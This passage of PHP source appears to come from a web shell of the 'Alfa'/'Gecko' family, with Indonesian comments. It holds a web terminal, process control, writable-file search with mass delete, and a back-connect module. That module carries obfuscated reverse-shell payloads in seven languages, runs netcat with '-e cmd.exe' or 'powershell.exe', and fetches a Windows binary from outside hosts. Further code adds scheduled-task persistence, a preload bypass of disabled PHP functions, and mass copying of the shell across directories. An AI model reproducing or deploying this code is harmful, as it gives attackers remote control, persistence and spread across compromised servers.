    return (isset($GLOBALS['sys']) && $GLOBALS['sys'] === 'win');
}

function mini_pre($text)
{
    return '<pre style="background:#000;padding:10px;color:#0f0;border:1px solid #0f0;overflow:auto;text-align:left;width:98%;">'
         . htmlspecialchars((string)$text, ENT_QUOTES, 'UTF-8') . '</pre>';
}

function mini_html_pre($html)
{
    return '<pre style="background:#000;padding:10px;color:#0f0;border:1px solid #0f0;overflow:auto;text-align:left;width:98%;">'
         . $html . '</pre>';
}

/* ---------------- TERMINAL (alfaterminalExec dari manager.php) ---------------- */
function mini_terminal_run($cmd, $cwd)
{
    $cmd = (string)$cmd;
    if ($cmd === '') { return array('html' => '', 'path' => ''); }
    $_POST['alfa1'] = $cmd;
    $_POST['c'] = (string)$cwd;
    $_POST['ajax'] = 'true';
    ob_start();
    alfaterminalExec();
    $j = ob_get_clean();
    $d = json_decode($j, true);
    if (!is_array($d)) { return array('html' => htmlspecialchars($j, ENT_QUOTES, 'UTF-8'), 'path' => ''); }
    return array(
        'html' => isset($d['output']) ? (string)$d['output'] : '',
        'path' => isset($d['path']) ? trim((string)$d['path']) : '',
    );
}

/* ---------------- PROC ---------------- */
function mini_proc_render()
{
    /* tombol Delete/Pause/Start/Restart -> kontrak alfa yang dipahami alfaproc() */
    if (isset($_POST['proc_go'])) {
        $_POST['alfa1'] = '__tasklist__';
        $_POST['alfa2'] = isset($_POST['proc_act']) ? (string)$_POST['proc_act'] : '';
        $_POST['alfa3'] = isset($_POST['proc_task']) ? (string)$_POST['proc_task'] : '';
        $_POST['alfa4'] = isset($_POST['proc_os']) ? (string)$_POST['proc_os'] : '';
    } elseif (isset($_GET['procview']) && (string)$_GET['procview'] !== '') {
        $_POST['alfa1'] = (string)$_GET['procview'];
    } elseif (!isset($_POST['alfa1']) || (string)$_POST['alfa1'] === '') {
        $_POST['alfa1'] = mini_sys_win() ? 'tasklist /V' : 'ps aux';
    }
    $_POST['c'] = isset($GLOBALS['cwd']) ? $GLOBALS['cwd'] : getcwd();
    $_POST['ajax'] = 'true';
    ob_start();
    alfaproc();
    return ob_get_clean();
}

/* ---------------- SEARCH ---------------- */
function mini_search_wfile_render($dir, $ext, $method)
{
    $dir = (string)$dir;
    $ext = ($ext === '') ? '*' : (string)$ext;
    $method = ($method === '' || $method === 'str' || $method === 'name') ? 'files' : (string)$method;
    if ($dir === '' || !@is_readable($dir)) {
        return '<div style="color:#f55;">FAIL: dir tidak terbaca: ' . htmlspecialchars($dir, ENT_QUOTES, 'UTF-8') . '</div>';
    }
    $list = '';
    if ($method === 'files' || $method === 'dirs' || $method === 'all') {
        ob_start();
        Alfa_Searcher($dir, $ext, $method);
        $list = ob_get_clean();
    }
    $n = substr_count($list, 'class="wfile_cb"');
    $dd = htmlspecialchars($dir, ENT_QUOTES, 'UTF-8');
    $de = htmlspecialchars($ext, ENT_QUOTES, 'UTF-8');
    $dm = htmlspecialchars($method, ENT_QUOTES, 'UTF-8');
    $h  = '<div style="border:1px solid #333;padding:8px;margin-top:8px;">';
    $h .= '<div style="color:#0f0;font-weight:bold;margin-bottom:4px;">| ' . ($method === 'files' ? 'Find All Writable Files' : ($method === 'dirs' ? 'Find All Writable Dirs' : 'Find All Readable And Writable Files')) . ' |</div>';
    $h .= '<form method="post">';
    $h .= '<input type="hidden" name="wfile_dir" value="' . $dd . '">';
    $h .= '<input type="hidden" name="wfile_ext" value="' . $de . '">';
    $h .= '<input type="hidden" name="wfile_method" value="' . $dm . '">';
    if ($method === 'files') {
        $h .= '<label style="cursor:pointer;font-weight:bold;color:#0f0;"><input type="checkbox" id="wfile_all" onclick="miniSelAll(this)"> Select all (<span id="wfile_cnt">' . (int)$n . '</span> file)</label>';
        $h .= '<div id="wfile_list" style="max-height:340px;overflow:auto;margin:6px 0;border:1px solid #333;padding:6px;text-align:left;">';
        $h .= ($list === '') ? '<span style="color:#888;">tidak ada file yang cocok</span>' : $list;
        $h .= '</div>';
        $h .= '<div style="display:flex;gap:8px;align-items:center;flex-wrap:wrap;">';
        $h .= '<input type="submit" name="wfile_act" value="delete" style="background:#900;color:#fff;padding:5px 14px;border:0;cursor:pointer;font-weight:bold;">';
        $h .= '<input type="submit" name="wfile_act" value="backup" style="background:#125a3a;color:#0f0;padding:5px 14px;border:0;cursor:pointer;font-weight:bold;">';
        $h .= '<span style="color:#fa0;font-size:12px;">backup disimpan ke /tmp -> /var/tmp -> /dev/shm (yang pertama writable)</span>';
        $h .= '</div>';
    } else {
        $h .= '<div id="wfile_list" style="max-height:340px;overflow:auto;margin:6px 0;border:1px solid #333;padding:6px;text-align:left;">';
        $h .= ($list === '') ? '<span style="color:#888;">tidak ada yang cocok</span>' : $list;
        $h .= '</div>';
    }
    $h .= '</form>';
    $h .= '<script>function miniSelAll(b){var cs=document.querySelectorAll("#wfile_list .wfile_cb"),i;for(i=0;i<cs.length;i++){cs[i].checked=b.checked;}var c=document.getElementById("wfile_cnt");if(c){c.textContent=cs.length;}}</script>';
    $h .= '</div>';
    return $h;
}

function mini_search_render()
{
    $out = '';
    if (isset($_POST['wfile_act'])) {
        $sel = (isset($_POST['wfile_sel']) && is_array($_POST['wfile_sel'])) ? $_POST['wfile_sel'] : array();
        $act = (string)$_POST['wfile_act'];
        $sdir = isset($_POST['wfile_dir']) ? (string)$_POST['wfile_dir'] : '';
        $sext = isset($_POST['wfile_ext']) ? (string)$_POST['wfile_ext'] : '*';
        $smeth = isset($_POST['wfile_method']) ? (string)$_POST['wfile_method'] : 'files';
        if (empty($sel)) {
            $out .= '<div style="color:#fa0;border:1px solid #555;padding:6px;margin-top:8px;">no file selected (centang checkbox / Select all dulu)</div>';
        } else {
            $paths = alfaWFileList(implode("\n", $sel));
            $out .= ($act === 'backup') ? alfaWFileBackup($paths) : alfaWFileDelete($paths);
        }
        $out .= mini_search_wfile_render($sdir, $sext, $smeth);
        return $out;
    }
    if (isset($_POST['wfile_go'])) {
        $d = isset($_POST['sdir']) ? (string)$_POST['sdir'] : '';
        $e = isset($_POST['sext']) ? (string)$_POST['sext'] : '*';
        $m = isset($_POST['smethod']) ? (string)$_POST['smethod'] : 'files';
        return mini_search_wfile_render($d, $e, $m);
    }
    if (isset($_POST['str_go'])) {
        $d = isset($_POST['sdir']) ? (string)$_POST['sdir'] : '';
        $q = isset($_POST['sstring']) ? (string)$_POST['sstring'] : '';
        $e = isset($_POST['sext']) ? (string)$_POST['sext'] : '*';
        $m = (isset($_POST['smethod']) && (string)$_POST['smethod'] === 'name') ? 'name' : 'str';
        ob_start();
        Alfa_StrSearcher($d, $q, $e, $m);
        return ob_get_clean();
    }
    return '';
}

/* ---------------- BC (payload manager.php, jalur eval di-whitelist) ---------------- */
function mini_bc_diag($shell, $path, $ip, $port)
{
    $av = array();
    foreach (array('shell_exec', 'exec', 'system', 'passthru', 'popen', 'proc_open') as $f) {
        if (function_exists($f) && _alfa_shell_func_ok($f)) { $av[] = $f; }
    }
    $s  = "[ output KOSONG ] perintah tidak menghasilkan stdout/stderr sama sekali.\n";
    $s .= "  --- diagnostic ---\n";
    $s .= "  OS            : " . PHP_OS . "  (sys=" . (mini_sys_win() ? 'win' : 'unix') . ")\n";
    $s .= "  path dipakai  : " . $path . "\n";
    $s .= "  target shell  : " . $shell . "\n";
    $s .= "  shell funcs   : " . (count($av) ? implode(', ', $av) : "SEMUA DISABLED") . "\n";
    $s .= "  COM/WScript  : " . (class_exists('COM') ? "ADA" : "TIDAK ADA") . "\n";
    $s .= "  IP:port       : " . $ip . " : " . $port . "\n";
    $s .= "  ---\n";
    $s .= "  Kalau SEMUA DISABLED -> PHP tidak bisa spawn proses, BC mati.\n";
    $s .= "  Kalau funcs ADA tapi kosong -> perintah jalan tapi gagal diam-diam (cek IP/firewall).";
    return $s;
}

function mini_bc_run($lang, $ip, $port, $method, $ncpath)
{
    /* payload dari manager.php (baris7334-7340) — verbatim */
    $php="7VZta9swEP5e6H9QjaE2S5uXfhg0pDBYPw7KVtiHtjOOLNcitqVJ8pKxpb99d36L4zid17WwQV1wrbvTo0e6Oz1hSgnlKSaFMjy9d0bu9PBAM+MZnjAv5gk3hU3MPZ7ImFNuvDDOdOSg1Ta+umdGkxlhKxmLgDkWsQaktOchFL3js7O3OFj6MEizOMYBaw50BAMLUIAJub78+GG2Mkwl06tP49nxrX31+f3F8bR0g206nPN0CJNOuIXTE5z9QN7FoU+umZ8QHbE4Jg/k8AD9PCQOFVlqnIqyS2ZAyyU/Dg8IPLYEgNI3LU05I6saGRzBogFa1oTFmu1BnXSi6pvRXRO5No/vtpfw6SJfomAdZik1XKQeW3FttHMsaWpiLxRqcew2FuIBTN748vSgBzEK74yc4IYBxzjjtru0j5p2KTRfeVANmgeO2wFQUkTe1dlsGGHatVGQC08LuoCa0kx9Y8qxDJXnw+HoNP87t8gp0IeaYUqlovgP8yoiFURZkyKDw9YDclYztenOQj6lTGJcczcQYkQslsBAZ3MYOTKSXpb6CXPcARkBpptv0lrydLMPfMKl4oY5NgV2CdCFtNElHskpsS6sahF8lhGPGZ4oOQKk0Ici2UKqiyLE1ANic3J97orde4lvaORYQxrcEufmy62+e+MOOfYWnpVS7g5ujh1gGYB7U1VtdK69gCsHIgGCRtV3R7QtAGt7r62oTRsYxZPmEduyPEysFov8/En2RnzNIMIlc8jgooWP6AUNHxr7coWTkIi1k4TWxGbGRHNv60ZWaSw0a+WgMtalU2xxbzU059oB1ryvlP/dGZHZRflpSS4ZJM5SFtTZuMOxRMek27G1gFTY5EpQT0iWAstogKtiUXDZjMSUHEGmFdMiUxTYSqyY7d7Hp9Fe8xi6B0UAweCygp7oFTnuHTnpFUlbQWVPGZXt9lJ+QzIRYhaxyIrvgpXbXVO28uss5Tms9lBSbHdCzTFmFO4U5UPkEl8MXqheXS3MU6+xgvL3dCvHmwDggyKO6q42rOqtyorN21HrxwjU2+vDog5+nAp9EovJn7CY/D2Ljl7XXb3eeQEUp73PM97r2S6gvFcrb61p6+YPiEo9Ufa31TNEOSsaPSrvfZbia0v/nknb9LNr207uXrWtib9P2+AHa1910z3UrYeQ6VchexEh008SMv0kIdMvLmS65+Wt/ych0/+EkP2ORV8he2nN+gU=";
$python="pVRtT9swEP6cSv0PxptWR80M7YY0wYJUQZjQBlRtp30AVqXOpYmWOpHtQPnCb5/tJG1AHUKaqra+V99z95zf7e2XUuwvUr4P/B4VjyrJebeTropcKCTAk+WiEDkDKb1cevJRf3P2B5Sn0hV0O4WPcbeT2N8IYiQTyDLC3KNuxzFx/jaejvMCOGGe9fFnotTZVZSX6pnTxTgwahBilzrlL7WuvkmAKgVHRk2rlFRAGBG336h0upZqVSjiUuAsj4D0ShV//NLTeSoIIVNpzmsMaYxySXm4gj0fc4WNzol9RuM0A54Tc7ujPXRjFKwIhrVt3CyYXPprBWJ1PJ4O/N778a+zk95xbdWqY9tymaCPKfr6AfelEiR2+xidtIXhVjIXQSbBFvCQ6NuR6aAVHSUeq4MjdGkC2D0ZHAw/uzQCCxFbiNgW68CaQaFq/yKUstI2uR2DWWMjwj05qDXOwhdAJYSCJQSz6BaRm9+38q7vYk94cRYupXG4+HZ1PQlOR9PAreN0qkWTo+5lEaqEpjJKBVnQpcjLggxcd+NkmsmSF9bGqEcJPCL/mmDj18Ki8xl+WVYKt11JqVDII4tUnw3WOruRKkebB9XkOg+11HCkqeBoSz58y3FfF78ExR4Mz/CJ3omlr5lBQ7G810tV9XXp+v7Q7oe/vBncdTuQtSyf2hYn0YehddGVwDpVuhtm6VKuSKFP0q+2kVZ/pJZG5/OLq2BWryqdXp9+n09nk2B0aWI0TGUsebEJmF7/mBuvdsx8EvycBqOzs4lnLn1ZvaSawREh+IDaD/YKOwBJs1TvAieHRjLM1Csfur7uAjPEsyvT4qB5R6jMAAqLbTu8navXUIDgJzTK4hDNIFyhqZkvetIT2M2JLSFeC8ebp2F3ls3D8KwZdmAGJtLEzTkHpghJ6mbsxnn4Bpzy/3C+Fv5GnNL9Cw==";
$perl="lZLRjpNAFIav26TvMOJsC8kYWr1bpJFQ3DRrS8OwGmOVsPSsTKQDgVm3m+722Z0BVifGGL0755/Dd+Abnj+zb5vavmbcBv4dVVAXo+FtA2gZnp/TMvsGwhkNcdm4+EuoqiZ3DThUZS1QHEQr9yCg3jsbOnMnW7z5sNjOJ05/LkOnJTc5esEM+TS7MRXqtLfvZMysY4s788MV3QT+GbIvDedRLhHuVxBVXYry+p6nezAnIqsmliQ07SuZlIw3b5PlOojJmIb+ZULjKPBWBAvr4WHHwLS6bW+86OK9686s42g4wJWLVf9p+lmeDhoQilZWCkfDd4kCSSANkyi4ooG3WERkpkAD+RE7OaTG092uThg3cUWWazWSeOuPlrZ1ULBGAJfjr/Q0zTKQm3xCrW65JPrEOCGvuElRDOke0RyKAp223CDTdqisgCMaL5ZrYrwe+4bzFIRXMTHmehJEUZ/I5+AAGZJqtfVZUTZg+pbTFfRnoehaI8laJ6lWB2QCTWUlLweK5pfYl38Si/O+nXUtcxkHkaSilNpyXQpO3d+cYqafZyXnkKn7wamet/boP9gze3vzMTUs5ynp9elR709FfxP4f946W3BU+kz5Jz3+AA==";
$ruby="tVb7b9M6FP7Z+SuMN0hzVxLGQ+h2N6vGU0ggqjG4QmQXtc5pYy11gu3QoW387fiVrqXt1ivd66p1es7n8/T52p07SSNFMmI8Af4di2b0I9jBhVK17CXJhKmiGcW0miajR08fn7nPQMC3hgnAoazoGajwWlAPVcGHUwiDIIcxlg09kwESoBrB8fHHZ5+/Dt4enbx6f/wuzqsZp0MJ8XSoaNEJp3LG+KV5TxmfzMKor0QDvfGwlBAAz51FAcPSOOlIJSJtOdV7gNgYv2IlxHDOpJJ9r9TagY8n5jCz0rg1EKvqqw7NGDbHbaRYFcCxSEU8kc2ok2RJ0iVZRiJsYT4N4aLRh46OX3+KS+ATVaTpfoD1MqIvD07Tn8k/Xx7c//P0Yr/75Go36dfpG65gAqLjEVFPB6vsGZmePB98APEdhI2TkG4dWQ1NZTykFGoHpHEtGFeY2DZgWUBZ4h6mFedAFeQZJxY3ggnj9sksHSivlO8FXljjlJoqsCUhnAPF0voZdwic15VQ+OTl8bv0XIGYHgw+7Kdhtjv4+0V2GB54vRYe2DskC3yf4eyv7N7dHGeHdnvodtIdm1c09wamsYuu2/TmPSYxifbIIVlCzQrdaVzq2CeglhMySwyZBAxCVOKZqEzypWlGziAT/d1kBe+rU8a0qKZ1mhKyAvEwY4fmOP4jYWshZpVp6e+ORiasG4aRM7zxRHt1cz0/VFXiR79TRhvRzse8QLcgXzChvWvLNwHNZd6k264jCw31ZcpmvRvLtC5pV6etE7oN/p+mBRtNvXkf11UNvFN2iSDRxSWrLlvzrDJsk+8RPZd7K76ugm3D/l22+L19FiBpc33vNfnN6QW4bMR1BjKmZbWQkUw5K4PWluvhErE9tAS5gdi0o1VqO9DSIrXf9k81x5oC+oAc4TrGsz8ejvF2Loory3pIbsFxyBEcQkvUhhAaa760jIaMu/+byFCb2Tzo1QullS1hSUdYWoJuISkbP1rDTMjLF6nIytBm4kHtoTU0g9rDi4zihUvk4US2d3bdmLCty29MsDmKdpBX3S5r/o1z8Mh10ym3nM4lp353m/8zsHbgkJ82E6WbM/1kJwz58XKTZ8FG8gs=";
$node="nVHLasMwEDwrkH8QvliCoEDTW8ih9BPSW/pAtdeRQJZcSXYKIfn2yrKd5tGWYh+Ed2d2NDtquMWu4juNV9jCRy0tkDQTUuVvlTUZOJdSFgnL6aQJZA3+nBrKlPaQ8xZ4eY52nRMhM9oZBRdXda1I6VUEKBUo6fxd6rkTaUBkQXo3rFLcF8aWrOQ+E2T+ugssSen3XFbmDD4hPSlyu20CMCi0ZafZ/jEFeuvFarWg++kEtXwRyGEvlgXzHtZgG7CkqHXmpdHERR5ybGelB5Ic8YMqOH5qV19HD8dnnbT74P7rtgqiMUcSjZ7jTjDnc6mZBVeXQOg1ZGrPws1Jzj1PZoMTTNqa7gcnsVoebpXB2pHjf40Npm+mUXcKpqTzoGPKm7uXtnmYTkA5wNfZ35+ydxfZPxqtoYu9V5nF19wsotx/HgH9lj76IXY0Mm80Mmg0LuHDFw==";
$c="tVJtb9owEP7cSv0PHp1ap/WAsO0TTaWoZBLaChHJNE0bilLHNKcZG8Vmgk7rb98lBArZi/alUqzcPff47nzPnYLicpkJcmVsBrqdX58cn+5hBaj738BMwl0TXJuOXS+E+QNuNP8mbCOghAU8HVCNwFIBVqhAUJbMU1C0NNLinjOepwW5QPP7l6nz4+T4qIwYxpn23D662PCSI4IV0ywrElAEShxmtLzveb3q1hG0Dahkls5Brj3/XTIcBXH/KbDQhfVyq5WhqdVAq4Lu1HH2OGX+tql+FVXS4cgfDCaJP/q84Rlv83JaF2DR+OZ9EsWTwL9l3ZojbEnSC0sNxj8kJaeiJpPgYxSUGdmZZgYehJ5RvW1hRl8YR6zA0jrRHagMU9DGBMiFcwasu3JrmsThCoXEtxufeynnoqrefeoJU3HWeiS+nKUkFumcRLmQkjx+VS3We7MlZstFD4mHnnvg9eqUayw7py2xKkdL4mBy662sKOb9MHK985fhp8H1eb+OIoSm4KSDj+qYnLyCVt2t1EZQXjk/8QhpBNlp+/pZtC23tLI2zN60nveDKPQWYjh1iWPdMi7dy31kl/2fGzEMw8k4HifxTbgTmXKtlOD2r8rWe9GIOY5z1T1Yj0pT87+amobnHnjPoanZaorfLw==";
$java="lVRNb9swDD2nQP+D4JM9BG6T04bCwz6ww4ABHZbeuhwUhbG12rIg0XGCNPvtoz7sumsvPdiWyCfy8ZGybHRrkP3he57LNn93c3khJyYF6G2XF7rb1FIwUXNrGa93/A54c7q8mGkj9xyBWeRIgJ1UvI4wjQwOCGpr2V1lgG8dfjzwXekOV0j2hkl7M3Xddvjkazv0DMgdOGhMn5+dvziQnbCSNpe2oMh+ScbCRTqHUJ9u92CM3MIk7r6VW2Y6lWae5wzNMSxmmyPC/ZptWMEU9Mxv3y8+LNc3wS8VMkFOyuPKTDdZdPSVrCEVH4vrjMVYM2KR90YipJv59VwMUG/f1Z2t0tH0asyz/4S34Ciq9NtBgEbZKgbZCXJSUZEWXDzcGS6Awnmwe4XqY72xY77shkuVkn5SlVQoN6UNIrjK3Dj43MHPRLMlXsnVRqorWyXeJXfp6mgRmrwE/GlaDQaPadLaXPEGkizH9kfbg/nKLRHKpdrC4XaXJr1USebkOcWo9EkC35itd9a/7DONHHMzx1YV1DX7+1uFzJPe9C75F9rbKOGqFQ+ArIp9C9voG7tL1F29eQ2qxKooFrH9M38NCppThBJMrrmxQBuPvr9eD/1YgaFZiqnskGpiTF2gAe242JwL17Gh0aGXUFtg/5NZvpVMEE1qwnrXYj1JPBFB6jmb8Dq/LgV7fGSv85newFK6siun/sQ8jvGzy1m2I3ZqH8HkH27HYKJxEuB+J3TwV6dQNuCOxyVNExxApDQ4WfxPkFo0tYtYMOmsX1CbOyJDAodePqFL90fRLxmO8EVOV8e49unluHyS0b/ecDPpOf8D";

    $lang   = trim((string)$lang);
    $ip     = trim((string)$ip);
    $port   = trim((string)$port);
    $method = ($method === 'bind') ? 'bind' : 'back';
    $isWin  = mini_sys_win();
    $allowLang = array('php', 'perl', 'python', 'ruby', 'node', 'c', 'java', 'bcwin', 'nccmd', 'ncps');
    if (!in_array($lang, $allowLang, true)) {
        return '<div style="color:#f55;">FAIL: bahasa tidak dikenal: ' . htmlspecialchars($lang, ENT_QUOTES, 'UTF-8') . '</div>';
    }
    if ($port === '' || ($method === 'back' && $ip === '')) {
        return '<div style="color:#f55;">[ isi IP dan Port dulu ]</div>';
    }
    $arg = ($method === 'bind') ? $port : ($port . ' ' . $ip);

    if ($lang === 'nccmd' || $lang === 'ncps') {
        $ncShell = ($lang === 'nccmd') ? 'cmd.exe' : 'powershell.exe';
        $nc = ncEnsure((string)$ncpath);
        if (empty($nc['ok'])) {
            $msg = isset($nc['msg']) ? $nc['msg'] : 'error';
            $s = '[ nc.exe belum siap: ' . $msg . ' ]';
            if (!empty($nc['readonly'])) {
                $s .= "\n" . '%temp% readonly - isi path folder tujuan nc.exe di field NC Path lalu ulangi.';
            }
            return mini_pre($s);
        }
        if (!$isWin) {
            return mini_pre('[ OS ] target UNIX (' . PHP_OS . ') - nc.exe binary WINDOWS, tidak bisa jalan di sini. Fitur nc cmd/powershell hanya untuk target Windows.');
        }
        $execPath = str_replace('/', '\\', $nc['path']);
        $ncCmd = '"' . $execPath . '" ' . $ip . ' ' . $port . ' -e ' . $ncShell;
        $o = alfaEx($ncCmd, true);
        if (!is_string($o) || trim($o) === '') {
            $o = mini_bc_diag($ncShell, $execPath, $ip, $port);
        }
        return mini_html_pre('<span style="color:#0f0;">[ CMD ] ' . htmlspecialchars($ncCmd, ENT_QUOTES, 'UTF-8') . "</span>\n" . htmlspecialchars($o, ENT_QUOTES, 'UTF-8'));
    }

    $tmpdir = ALFA_TEMPDIR;
    $name = $tmpdir . '/' . preg_replace('/[^a-z0-9]/i', '', $lang) . uniqid() . rand(1, 99999);
    eval('$lan=$' . $lang . ';');   /* $lang sudah di-whitelist di atas */

    if (in_array($lang, array('perl', 'ruby', 'python', 'node'), true)) {
        $dec = __get_resource($lan);
        if (!is_string($dec) || $dec === '') {
            return mini_pre('[ Failed...! ] decode payload gagal (base64/gzinflate) - payload manager.php tidak cocok');
        }
        if (!__write_file($name, $dec)) {
            return mini_pre('[ Failed...! ] tidak bisa menulis payload ke ' . $name);
        }
        if (!_alfa_can_runCommand(true, true)) {
            return mini_pre('[ Failed...! ] command execution tidak tersedia (disable_functions)');
        }
        if ($isWin) {
            /* windows: start /b -> latar belakang, request tidak menggantung */
            $out = alfaEx('start "" /b ' . $lang . ' ' . geckoEscapeshellarg($name) . ' ' . $arg);
        } else {
            $out = alfaEx($lang . ' ' . geckoEscapeshellarg($name) . ' ' . $arg . ' >/dev/null 2>&1 &');
        }
        if (trim((string)$out) === '') { $out = '[ Finished...! ] (dijalankan di background)'; }
        return mini_html_pre(htmlspecialchars($out, ENT_QUOTES, 'UTF-8'));
    }

    if ($lang === 'java' || $lang === 'c') {
        $code = __get_resource($lan);
        $suffix = $isWin ? '' : ' >/dev/null 2>&1 &';
        $out = nl2br(bcinit($lang, $code, '', $suffix));
        return mini_html_pre($out);
    }

    if ($lang === 'bcwin') {
        $dest = ALFA_TEMPDIR . '/bcwin.exe';
        if (!is_file($dest)) {
            $ok = ncFetch('http://solevisible.com/bc/windows.exe', $dest);
            if (!$ok) { $ok = ncFetch('https://raw.githubusercontent.com/tangsel1928/localroot/main/nc.exe', $dest); }
            if (!$ok || !is_file($dest)) { return mini_pre('[ Failed...! ] download bcwin.exe gagal (cek koneksi outbound)'); }
        }
        if (!$isWin) {
            return mini_pre('[ OS ] target UNIX (' . PHP_OS . ') - binary Windows tidak bisa jalan di sini.');
        }
        $out = alfaEx('start "" /b ' . geckoEscapeshellarg($dest) . ' ' . $ip . ' ' . $port);
        if (trim((string)$out) === '') { $out = '[ Finished...! ] (dijalankan di background)'; }
        return mini_html_pre(htmlspecialchars($out, ENT_QUOTES, 'UTF-8'));
    }

    /* php: payload ditulis lalu dijalankan CLI di background (aman untuk request) */
    $code = __get_resource($lan);
    if ($code === false) { return mini_pre('[ Failed...! ] decode payload gagal'); }
    $target = ($method === 'bind') ? $port : $port . ' ' . $ip;
    $code = '$target = "' . $target . '";' . "\n" . $code;
    if (!$isWin) {
        $phpf = $name . '.php';
        if (!__write_file($phpf, $code)) { return mini_pre('[ Failed...! ] tidak bisa menulis payload'); }
        $bin = (defined('PHP_BINARY') && PHP_BINARY !== '') ? PHP_BINARY : 'php';
        $out = alfaEx(geckoEscapeshellarg($bin) . ' ' . geckoEscapeshellarg($phpf) . ' >/dev/null 2>&1 &');
        if (trim((string)$out) === '') { $out = '[ Finished...! ] (dijalankan di background)'; }
        return mini_html_pre(htmlspecialchars($out, ENT_QUOTES, 'UTF-8'));
    }
    ob_start();
    eval($code);
    $o = ob_get_clean();
    return mini_html_pre(($o !== '' ? $o : '') . '<center><span style="color:#0f0;">[ Finished...! ]</span></center>');
}

function mini_bc_form($lang, $ip, $port, $method, $ncpath)
{
    $cbArr = array('php' => 'Php', 'perl' => 'Perl', 'python' => 'Python', 'ruby' => 'Ruby',
                   'c' => 'C', 'java' => 'Java', 'node' => 'NodeJs', 'bcwin' => 'Windows',
                   'nccmd' => 'nc cmd.exe', 'ncps' => 'nc powershell.exe');
    $h  = '<form method="post" style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;">';
    $h .= '<input type="hidden" name="bc_go" value="1">';
    $h .= 'Method: <select name="bc_method" style="background:#222;color:#fff;border:1px solid #444;">';
    $h .= '<option value="back"' . ($method === 'back' ? ' selected' : '') . '>Reverse Shell</option>';
    $h .= '<option value="bind"' . ($method === 'bind' ? ' selected' : '') . '>Bind Port</option></select>';
    $h .= 'Use: <select name="bc_lang" style="background:#222;color:#fff;border:1px solid #444;">';
    foreach ($cbArr as $k => $v) {
        $h .= '<option value="' . $k . '"' . ($lang === $k ? ' selected' : '') . '>' . $v . '</option>';
    }
    $h .= '</select>';
    if ($method !== 'bind') {
        $h .= 'IP: <input type="text" name="bc_ip" value="' . htmlspecialchars($ip, ENT_QUOTES, 'UTF-8') . '" style="width:130px;">';
    }
    $h .= 'Port: <input type="text" name="bc_port" value="' . htmlspecialchars($port, ENT_QUOTES, 'UTF-8') . '" style="width:70px;">';
    $h .= 'NC Path: <input type="text" name="bc_ncpath" value="' . htmlspecialchars($ncpath, ENT_QUOTES, 'UTF-8') . '" style="width:220px;" placeholder="opsional (nc.exe)">';
    $h .= '<button type="submit" style="padding:5px 14px;">&gt;&gt;</button>';
    $h .= '</form>';
    $h .= '<div style="color:#aaa;font-size:12px;margin-top:6px;">';
    $h .= ($method === 'bind')
        ? 'Tekan <b style="color:#f55;">&gt;&gt;</b> lalu jalankan <b style="color:#f55;">nc server_ip port</b> di komputer kamu.'
        : 'Jalankan <b style="color:#f55;">nc -l -v -p port</b> di komputer kamu lalu tekan <b style="color:#f55;">&gt;&gt;</b>.';
    $h .= ' Payload php/python/perl/ruby/node dijalankan di background agar halaman tidak menggantung.';
    $h .= '</div>';
    return $h;
}

$gecko_out = null;
$selOs = 'linux';
if ($tab === 'recover' && isset($_POST['gecko_recover'])) {
    if (isset($_POST['os']) && in_array((string)$_POST['os'], array('linux', 'windows', 'windowsbc'), true)) {
        $selOs = (string)$_POST['os'];
    }
    $gdir  = isset($_POST['dir']) ? trim((string)$_POST['dir']) : '';
    $gfile = isset($_POST['file']) ? trim((string)$_POST['file']) : '';
    $gurl  = isset($_POST['url']) ? trim((string)$_POST['url']) : '';
    $wantPersist = (isset($_POST['persist']) && (string)$_POST['persist'] === '1');
    $gps1   = isset($_POST['ps1path']) ? trim((string)$_POST['ps1path']) : 'C:/Windows/Temp/file.ps1';
    $gtask  = isset($_POST['taskname']) ? trim((string)$_POST['taskname']) : 'RevSecure';
    $gip    = isset($_POST['bcip']) ? trim((string)$_POST['bcip']) : '';
    $gport  = isset($_POST['bcport']) ? trim((string)$_POST['bcport']) : '443';
    $r = null;
    $record = array();
    if ($selOs === 'windowsbc') {
        $r = geckoWinBcRecoverRun($gps1, $gip, $gport, $gtask);
        if (!empty($r['ok']) && !empty($r['task'])) { $record = array('ps1' => $gps1, 'bc' => $gip . ':' . $gport); }
    } elseif ($selOs === 'windows') {
        $r = geckoWinRecoverRun($gdir, $gfile, $gurl, $gps1, $gtask);
        if (!empty($r['ok']) && !empty($r['task'])) { $record = array('ps1' => $gps1); }
    } else {
        $r = geckoRecoverTarget($gdir, $gfile, $gurl, true);
        if (!empty($r['ok']) && $wantPersist && function_exists('geckoRecoverDeployPersistence')) {
            $gecko_out = array('title' => '=== recover ===', 'r' => $r);
            $gecko_out['persist'] = geckoRecoverDeployPersistence($gdir, $gfile, $gurl);
            $r = null;
        }
    }
    if ($r !== null) {
        if (!empty($record) && !empty($r['task'])) {
            /* Linux tidak dicatat - hanya Windows Task Scheduler (paritas manager.php) */
            alfaRecoverTaskAdd('windows', (string)$r['task'], 'schtasks', $record);
        }
        $title = ($selOs === 'linux') ? '=== recover ===' : '=== recover (windows' . ($selOs === 'windowsbc' ? ' bc' : '') . ') ===';
        $gecko_out = array('title' => $title, 'r' => $r);
    }
}
if ($tab === 'preload' && isset($_POST['gecko_preload'])) {
    $pmode = isset($_POST['pmode']) ? (string)$_POST['pmode'] : 'cmd';
    if ($pmode === 'recover') {
        $gdir = trim((string)$_POST['dir']);
        $gfile = trim((string)$_POST['file']);
        $gurl = trim((string)$_POST['url']);
        $wantPersist = (isset($_POST['persist']) && (string)$_POST['persist'] === '1');
        $r = geckoBypassRecover($gdir, $gfile, $gurl, $wantPersist);
        $gecko_out = array('title' => '=== preload recover ===', 'r' => $r);
    } else {
        $cmd = trim((string)$_POST['pcmd']);
        $r = geckoBypassRun($cmd);
        $gecko_out = array('title' => '=== preload cmd ===', 'r' => $r);
    }
}
if ($tab === 'mass' && isset($_POST['gecko_mass'])) {
    $src = trim((string)$_POST['src']);
    $base = trim((string)$_POST['base']);
    $mode = isset($_POST['mode']) ? (string)$_POST['mode'] : 'v1';
    $v2 = ($mode === 'v2');
    $v3 = ($mode === 'v3');
    $r = geckoMassCopyRun($src, $base, true, $v2, 0, 0, $v3, $mode);
    $gecko_out = array('title' => '=== mass copy ===', 'r' => $r);
}

/* ---- Proc (alfaproc dari manager.php, UI tombol sudah jadi form POST) ---- */
$proc_html = '';
if ($tab === 'proc') { $proc_html = mini_proc_render(); }

/* ---- Search (Alfa_Searcher / Alfa_StrSearcher / alfaWFile* dari manager.php) ---- */
$search_html = '';
if ($tab === 'search') { $search_html = mini_search_render(); }

/* ---- BC (payload manager.php; bahasa di-whitelist sebelum eval) ---- */
$bc_html = '';
